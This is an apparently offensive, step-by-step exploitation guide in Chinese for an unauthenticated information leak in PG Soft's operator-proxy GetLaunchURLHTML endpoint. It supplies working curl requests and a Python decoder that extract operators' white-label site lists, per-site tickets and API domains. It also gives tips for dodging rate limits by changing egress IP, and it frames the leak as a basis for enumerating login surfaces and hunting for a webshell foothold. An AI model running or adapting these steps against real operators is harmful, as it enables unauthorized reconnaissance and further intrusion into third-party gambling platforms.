# PG Soft operator-proxy GetLaunchURLHTML 无鉴权信息泄露（v1 / v2 双前缀）

## 结论

`POST /web-api/operator-proxy/{v1,v2}/Game/GetLaunchURLHTML`（Host: `public-api.<operator-domain>`）
只要求表单字段 `ot` 非空，**不校验其值**，无需任何会话即返回约 30KB 的 game-launcher HTML；
HTML 末尾内嵌 `base64(msgpack)` 配置，泄露运营商全部白标会员站点、static 域与逐站票据、API base 域名。

- 现象 A：`OperatorToken=<x>` → `{"dt":null,"err":{"cd":"2002","msg":"The OperatorToken field is required."}}`（报错文案非真字段名）
- 现象 B：`ot=<任意非空>` → 200 / ~30271B（v1）、~30279B（v2）`<title>game-launcher BY PG SOFT&reg;</title>`
- 现象 C：`ot=1` / `ot=<UUID 格式>` / `ot=<真实 ot>` 返回同一份站点清单 → 无 token 校验
- 现象 D：v1 与 v2 同源（同一 `operator-service-proxy` upstream），去 tid/ci/时间戳后响应逐字节相同

## 前置条件

- 目标为 PG Soft 运营商架构，`public-api.<operator-domain>` 公网可达。
- 命中特征：`x-envoy-decorator-operation: operator-service-proxy.backend-team.svc.cluster.local:80/*`
- 零账号 / 零 Cookie / 零 Token。
- 必须直连：`curl --noproxy '*'`，Python 用 `requests.Session(); s.trust_env = False`。
- 限速 ≥1s/请求（边缘约 1 req/s）。

## 路由前缀判型（先做这一步）

同一服务存在多个已注册的版本前缀（实测 v1 与 v2）。判型只需一发空请求：

```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/web-api/operator-proxy/v2/zzP32537' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data ''
```

| 响应 | 含义 |
|---|---|
| 404 + `x-envoy-decorator-operation: operator-service-proxy...` + **0 字节** | 前缀已注册，被路由到 operator-service-proxy，值得继续打 |
| 404 + `{"error_msg":"404 Route Not Found"}`（36 字节） | APISIX 未注册该前缀（如 `/web-api/login1/`、`/web-api/hz-login/`），放弃 |

实测：`operator-proxy/v1`、`operator-proxy/v2` 均为 0B + 同 upstream。**v1 被封/下线时先试 v2。**

## 复现

### 1) 字段名探针

```bash
curl -sk --noproxy '*' -X POST \
  'https://<HOST>/web-api/operator-proxy/v2/Game/GetLaunchURLHTML' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'OperatorToken=zzGARBAGEzz'
```

期望：

```json
{"dt":null,"err":{"cd":"2002","msg":"The OperatorToken field is required.","tid":"…","at":0}}
```

### 2) 真字段 ot + 任意非空值

```bash
curl -sk --noproxy '*' -o garbage.html -w '%{http_code} %{size_download}\n' \
  -X POST 'https://<HOST>/web-api/operator-proxy/v2/Game/GetLaunchURLHTML' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'ot=zzGARBAGEzz'
```

期望：`200 30279` 左右，正文含 `<title>game-launcher BY PG SOFT&reg;</title>`，末尾形如：

```js
…("gqFthKN0aWTZ…<base64>…")}();
```

### 3) 换值矩阵（确证不校验）

同一请求分别用 `ot=zzGARBAGEzz`、`ot=<任意 UUID>`、`ot=<真实运营商 ot>`（真实值入库时脱敏为 `<REDACTED-OT>`），
各次 200，把 `tid`/`ci`/时间戳与 base64 段抹掉后 `diff` 为空 → 服务端不做 token 有效性校验。

### 4) 解 base64 → msgpack

```python
#!/usr/bin/env python3
# decode.py  usage: python3 decode.py garbage.html
import re, base64, sys, json
import msgpack

html = open(sys.argv[1], 'rb').read().decode('utf-8', 'replace')
m = re.findall(r'\("([A-Za-z0-9+/=_-]{200,})"\)', html)
if not m:
    m = re.findall(r'"([A-Za-z0-9+/=_-]{200,})"', html)
assert m, 'no base64 blob found'
b = m[-1].replace('\n', '')
b += '=' * (-len(b) % 4)
raw = base64.b64decode(b)
cfg = msgpack.unpackb(raw, raw=False, strict_map_key=False)
print(json.dumps(cfg, ensure_ascii=False, indent=2))
```

### 5) 输出结构（字段含义）

```json
{
  "m": {"tid": "…", "ci": "<出口IP>", "rt": "<gif>.gif", "at": "healthcheck"},
  "f": [
    {
      "u": "https://m.<wl-1>.com/0/index.html?ot=<REDACTED-OT>",
      "w": 10,
      "rd": [{"v": "static.<wl-1>.com", "w": 100,
              "hv": "<ticket>", "us": "<ticket>",
              "ust": "https://static.<wl-1>.com/<gif>.gif?sign=1794648258-…"}],
      "ad": [{"v": "api.<api-1>.com", "w": 10},
             {"v": "api.<api-2>.com", "w": 60},
             {"v": "api.<api-3>.com", "w": 30}]
    },
    {"u": "https://m.<wl-2>.com/…", "w": 0.5},
    {"u": "https://m.<wl-3>.com/…", "w": 10},
    {"u": "https://m.<wl-4>.com/…", "w": 80.5}
  ]
}
```

- `m.ci`：请求方出口 IP（可确认自身出口/中间盒）
- `m.rt` / `m.at`：健康检查 gif 与追踪参数
- `f[]`：运营商白标会员站点清单，`w` 为流量权重
- `f[].rd[]`：该站 static 资源域与逐站验证票据 `hv/us/ust`
- `f[].ad[]`：API base 域名与权重分布

用途：白标会员域 → 各站登录/注册/游戏面枚举；API base 域 → 后续 game-api 请求目标；static 域 → 拉前端 bundle 还原接口。

## 判据

| 观察 | 结论 |
|---|---|
| 空请求 404 + 0B + `x-envoy-decorator-operation: operator-service-proxy...` | 该版本前缀已注册 |
| 空请求 404 + 36B `{"error_msg":"404 Route Not Found"}` | APISIX 未注册，放弃该前缀 |
| 200 + `cd=2002` 提示 OperatorToken 必填 | 字段名探针命中，换 `ot` |
| 200 + ~30KB + `game-launcher BY PG SOFT&reg;` | 未鉴权读取成立 |
| 多种 ot 取值返回同一 `f[]`/`ad[]` | 服务端未做 token 有效性校验，非“撞对了 token” |
| v1 与 v2 响应去 tid/ci 后相同 | 两前缀同源同一 upstream |
| GET 同路径 405 | handler 只接 POST |
| 同前缀其它方法 404/0B 同 upstream | 除本 handler 外该服务面无可读兄弟接口 |

## 失败常见原因

1. **405**：用了 GET。
2. **200 但 ~100B 的 err 2002**：字段名写成 `OperatorToken`/`operatorToken`，真名是 `ot`。
3. **403 / 验证码 / 连接复位**：命中边缘限速（约 1 req/s），降速到 ≥5s 或换出口 IP，且不要走本机代理。
4. **msgpack ExtraData / Unpack failed**：base64 补 `=` padding、去换行；`strict_map_key=False`。
5. **拿到代理错误页**：漏了 `--noproxy '*'`。
6. **该前缀 36 字节 Route Not Found**：版本前缀不存在，换个版本号或回到 v1。

## 边界（同批实测）

- 同前缀 28 个方法名（`Game/Get`、`Game/List`、`Operator/Get`、`Site/List`、`Subsites/Get`、
  `Whitelabel/List`、`Config/Get`、`Report/List`、`Player/Get` …）全部 404 / 0 字节 / 同 upstream，
  GET `GetLaunchURLHTML` → 405。只需记住这一个入口，不必再穷举方法名。
- v2 前缀的 6 个写语义方法（`Game/Set`、`Config/Set`、`Operator/Set`、`Site/Set`、`Upload/File`、
  `File/Upload`）全部 404 / 0B / 同 upstream → **该面无可写入口，不构成 webshell 落点**，按信息泄露定级收口。
- `api.<operator-domain>` 主机未注册同一 v2 路由（打 api 主机拿不到该前缀），只有 `public-api.*` 有。